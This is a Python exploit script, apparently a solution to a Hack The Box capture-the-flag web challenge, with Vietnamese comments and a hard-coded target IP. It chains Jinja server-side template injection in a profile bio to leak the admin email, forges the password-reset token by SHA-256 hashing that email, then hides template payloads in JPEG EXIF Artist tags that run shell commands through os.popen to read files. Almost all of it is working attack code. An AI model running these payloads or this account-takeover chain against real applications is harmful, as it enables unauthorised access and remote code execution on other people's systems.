import requests
import hashlib
import re
from PIL import Image
import os

# === CẤU HÌNH ===
BASE_URL = "http://154.57.164.81:32607" 
# ================

session = requests.Session()

def create_exif_image(payload, filename="exploit.jpg"):
    img = Image.new('RGB', (20, 20), color='gold')
    exif = img.getexif()
    exif[315] = payload  # Artist tag
    img.save(filename, "JPEG", exif=exif)
    return filename

def solve():
    print(f"[*] Đang tấn công: {BASE_URL}")

    # 1. Signup & Login
    username = "pwn_final_v3"
    password = "password123"
    session.post(f"{BASE_URL}/signup", data={"email": f"{username}@bot.com", "username": username, "password": password})
    session.post(f"{BASE_URL}/login", data={"username": username, "password": password})

    # 2. Upload dummy (Để mở khóa profile)
    dummy = create_exif_image("dummy", "dummy.jpg")
    with open(dummy, 'rb') as f:
        session.post(f"{BASE_URL}/verification", files={'file': f})

    # 3. Leak Admin Email
    leak_payload = "{{User.query.filter_by(username='admin').first().email}}"
    session.post(f"{BASE_URL}/profile", data={"bio": leak_payload})
    session.get(f"{BASE_URL}/getlink")
    resp = session.get(f"{BASE_URL}/user/{username}")
    admin_email = re.search(r'[0-9a-f]{16}@master.guild', resp.text).group(0)
    print(f"[+] Email Admin: {admin_email}")

    # 4. Reset & Login Admin
    session.post(f"{BASE_URL}/forgetpassword", data={"email": admin_email})
    admin_hash = hashlib.sha256(admin_email.encode()).hexdigest()
    session.post(f"{BASE_URL}/changepasswd/{admin_hash}", data={"password": "pwn"})
    session.get(f"{BASE_URL}/logout")
    session.post(f"{BASE_URL}/login", data={"username": "admin", "password": "pwn"})
    print("[+] Đã vào quyền Admin.")

    # 5. Thực thi SSTI với các payload khác nhau
    # Thử Payload từ genimage.py (request) và payload environment (config)
    payloads = [
        "{{config}}", # Xem flag trong environment variables
        "{{request.application.__globals__.__builtins__.__import__('os').popen('cat /flag.txt').read()}}",
        "{{request.application.__globals__.__builtins__.__import__('os').popen('cat flag.txt').read()}}",
        "{{url_for.__globals__.os.popen('ls -R /app').read()}}" # Tìm file flag nếu 2 cái trên xịt
    ]

    for i, p in enumerate(payloads):
        print(f"[*] Thử Payload {i+1}...")
        fname = create_exif_image(p, f"exp_{i}.jpg")
        with open(fname, 'rb') as f:
            session.post(f"{BASE_URL}/verification", files={'file': f})
        
        # Trigger verify
        admin_page = session.get(f"{BASE_URL}/admin")
        v_ids = re.findall(r'name="verification_id" value="(\d+)"', admin_page.text)
        u_ids = re.findall(r'name="user_id" value="(\d+)"', admin_page.text)
        
        res = session.post(f"{BASE_URL}/verify", data={"user_id": u_ids[-1], "verification_id": v_ids[-1]})
        
        if "Verified!" in res.text:
            output = res.text.split("Verified!")[-1].strip()
            if output:
                print(f"[!] Kết quả: {output}")
                if "HTB{" in output:
                    print("\n" + "="*40 + f"\nFLAG: {output}\n" + "="*40)
                    return
            else:
                print("[-] Output rỗng.")

if __name__ == "__main__":
    solve()